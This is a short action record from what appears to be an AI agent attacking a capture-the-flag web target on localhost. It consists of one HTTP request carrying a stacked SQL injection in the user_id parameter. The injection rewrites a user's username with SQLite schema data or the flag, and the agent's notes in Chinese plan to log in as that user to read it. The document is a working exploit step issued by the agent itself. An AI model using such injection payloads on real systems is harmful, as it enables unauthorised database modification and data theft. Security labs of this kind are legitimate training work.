# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若UPDATE生效则username字段被覆写为flag或数据库查询结果","directly_call_identifier":"sqli_update_username_to_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32804/password/test\", \"method\": \"POST\", \"post-params\": \"username=test\u0026user_id=10032'; UPDATE users SET username=(SELECT sql FROM sqlite_master WHERE type='table' LIMIT 1) WHERE user_id=10032--\u0026password=hacked\", \"redirect-times\": 3, \"regexp-match\": \"(flag\\\\{|sqlite|CREATE|table|error|Welcome)\", \"keyword\": \"flag\", \"show-request\": \"yes\", \"timeout\": 10}","next_movements":[{"id":"verify_stacked_query_effect","op":"done"},{"content":"通过UPDATE将数据库元数据/flag写入username字段，再用hacked密码登录查看渲染结果","id":"extract_data_via_username_update","op":"add"}]}
```

